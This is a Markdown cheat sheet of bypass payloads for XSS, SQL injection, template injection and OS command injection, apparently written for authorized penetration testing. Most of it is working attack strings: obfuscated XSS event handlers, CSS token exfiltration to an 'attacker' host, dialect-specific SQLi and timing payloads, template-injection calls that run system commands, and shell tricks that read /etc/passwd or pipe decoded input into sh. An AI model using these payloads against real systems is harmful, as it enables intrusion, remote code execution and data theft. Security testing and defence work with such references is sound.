# XSS, SQLi, SSTI & CMDi Polyglots and Filter Bypass Matrix

## 1. XSS Bypass Beyond `<script>`, `onload=`, `onerror=`

When WAF rules specifically block `script`, `onload=`, `onerror=`:

- **Focus / Animation / Scroll / State Events (zero `onload`/`onerror`)**:
```html
"><details open ontoggle=top['al'+'ert'](1)>
"><input autofocus onfocus=window['eval'](atob('...'))>
"><select autofocus onfocus=document.title='XSS-MARKER'>
"><textarea autofocus onfocus=...>
"><marquee onstart=...>
"><svg><animate onbegin=... attributeName=x dur=1s>
"><svg><set onbegin=...>
"><div style="content-visibility:auto" oncontentvisibilityautostatechange=...>
<div popover id=x></div><button popovertarget=x onbeforetoggle=...>
```
  (Chromium 114+ also supports `oncontentvisibilityautostatechange`, `popovertarget`/`onbeforetoggle`, and `onscrollend`.)
- **No-Equals (`=`) & No-Parentheses (`()`)**:
  - Template literals: `top['al\x65rt']`\`1\``
  - `onerror=alert\x281\x29` -> or `throw onerror=eval,'=1'` / `window.location='javascript:...'`
  - SVG script HTML-entity inside `<svg>` foreign content: `<svg><a xlink:href="javascript:&#x61;&#x6c;&#x65;&#x72;&#x74;(1)"><rect width=999 height=999/></a>` (when `javascript:` isn't stripped — test entity/tab `%09` splitting inside quotes: `java%09script:`)
- **POST Body / Cookie / Header Vector (if query string WAF only inspects GET)**:
  - JSP `ParamUtil.getString(request, "param")` / PHP `$_REQUEST` / ASP.NET `Request["param"]` often read POST form body OR multipart parameters identically to query params!
- **CSS / Style Context Breakout Failsafe**:
  - If quotes are blocked (`"` filtered) inside `style="background-image: url(INJECTION);"` -> test `-moz-binding`, JS/expression (legacy), CSS `url(https://attacker/exfil?tok=...)`, CSS attribute selectors `input[name=authToken][value^=a]{...}` for blind CSS token exfiltration if XSS is genuinely blocked! (Only report CSS exfiltration if secret actually exists and works in browser!)

## 2. SQL Injection Dialect & WAF Bypasses

| Blocked Token | MySQL / MariaDB | PostgreSQL | MSSQL | SQLite |
|---|---|---|---|---|
| Spaces | `/**/`, `%09`, `%0a`, `()` wrapping `SELECT(1)` | `/**/`, `()`, `$tag$` quoting | `/**/`, `%00`-`%20`, `+` | `/**/`, `%09`, `%0a` |
| Quotes | Hex `0x61646d696e`, `CHAR(...)`, `UNHEX(...)` | `$$string$$`, `CHR(65)\|\|CHR(66)` | `CHAR(97)+CHAR(100)`, `0x...` cast | `CHAR(...)` |
| `UNION SELECT` | `/*!50000UNION*//*!50000SELECT*/`, `uNiOn/**_**/aLl%0aSeLeCt` | Mixed case + CTE `WITH x AS (...)` | `UNION ALL SELECT` split comments | Same |
| `SLEEP` / timing | `BENCHMARK()`, heavy `RLIKE` ReDoS regex, Cartesian join `information_schema.columns` | `pg_sleep(5)` via `CASE`, `generate_series(1,5000000)` | `WAITFOR DELAY '0:0:5'` (stacked or `';...`), heavy `SYSOBJECTS` join | `LIKE('ABCDEFG...', UPPER(HEX(RANDOMBLOB(50000000/2))))` |
| Equal `=` | `LIKE`, `REGEXP`, `IN()`, `BETWEEN`, `STREQ`, `<=>`, `STRCMP` | `~`, `LIKE`, `BETWEEN`, `IN()` | `LIKE`, `IN()`, `BETWEEN` | `LIKE`, `GLOB`, `IN()` |

## 3. SSTI Engine Fingerprinting & Filterless Payloads

Probe `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`, `*{7*7}`, `@(7*7)` -> note exact math/error output:
- **Jinja2 / Python**: `{{7*'7'}}` -> `'7777777'`. Bypass `.` / `_` / `[]` filters: `attr()` filter, `request|attr('application')`, `|join`, hex `\x5f`, formatting `"%c%c"|format(95,95)`. Read subclasses safely via `namespace` / `cycler.__init__.__globals__`.
- **Twig (PHP)**: `{{7*'7'}}` -> `49`. `{{['id']|map('system')|join}}`, `{{_self.env.registerUndefinedFilterCallback("system")}}`.
- **Freemarker (Java)**: `${7*7}`, `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`, API builtin `?api`.
- **Pebble / Velocity / Thymeleaf**: Inspect Java reflection via `#class.forName('java.lang.Runtime')` or Spring SpEL `__${T(java.lang.Runtime).getRuntime().exec('...')}__::.x` URL path/fragment expression!
- **SSTI Non-Destructive Proof Rule**: Execute harmless read-only identity commands (`id`, `uname -a`, `printenv` redacted, canary file marker) ONLY when authorized, or demonstrate expression object inspection (`config.items()`, JVM class name) in strict non-destructive mode if OS execution is scoped out.

## 4. OS Command Injection Without Spaces, Slashes, or Keywords

- Spaces replaced: `${IFS}`, `$IFS$9`, `<`, `{cat,/etc/passwd}`, `\t` (`%09`)
- Slashes replaced: `${HOME:0:1}`, `$(echo . | tr '!' '/')`
- Quote/glob/concatenation keyword bypass: `c'a't`, `w\h\o\a\m\i`, `/bin/c?t`, `/b[i]n/i[d]`, `base64 -d<<<... | sh`, `${PATH:0:1}`
- Blind verification: always prefer OOB DNS/HTTP (`oast_token` -> `curl`/`nslookup`/`ping -c1`/`python3 urllib`) or deterministic timing diff over destructive mutations.
